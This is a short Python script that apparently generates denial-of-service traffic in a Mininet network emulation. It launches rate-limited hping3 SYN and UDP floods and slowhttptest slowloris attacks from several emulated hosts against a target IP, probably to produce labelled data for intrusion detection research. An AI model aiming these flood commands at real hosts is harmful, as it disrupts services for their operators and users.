import time

ATTACK_PLAN = [
  # (src_host, kind, seconds) - Very minimal duration to increase normal flows
  ("h2","syn_flood",3),
  ("h3","udp_flood",3),
  ("h4","slowloris",3),
  ("h6","syn_flood",3),
  ("h7","udp_flood",3),
  ("h8","slowloris",3),
  ("h10","syn_flood",3),
]

def start_attacks(net, target_ip):
    """Run attacks from specific Mininet hosts using host.cmd in background."""
    for src, kind, secs in ATTACK_PLAN:
        h = net.get(src)
        if kind == "syn_flood":
            # Reduced intensity: removed --flood flag and added rate limiting
            h.cmd(f'hping3 -S {target_ip} -p 80 -i u10000 >/tmp/{src}_syn.log 2>&1 &')
        elif kind == "udp_flood":
            # Reduced intensity: removed --flood flag and added rate limiting
            h.cmd(f'hping3 --udp {target_ip} -p 53 -i u10000 >/tmp/{src}_udp.log 2>&1 &')
        elif kind == "slowloris":
            # Reduced intensity: fewer connections and longer intervals
            h.cmd(f'slowhttptest -c 200 -H -i 20 -r 50 -t 15 -u http://{target_ip}/ '
                  f'>/tmp/{src}_slowloris.log 2>&1 &')
    time.sleep(max(s for _,_,s in ATTACK_PLAN))
    return [(net.get(src).name, kind, secs) for src, kind, secs in ATTACK_PLAN]

def stop_attacks(net):
    for h in ["h2","h3","h4","h6","h7","h8","h10"]:
        net.get(h).cmd("pkill -9 hping3 slowhttptest || true")
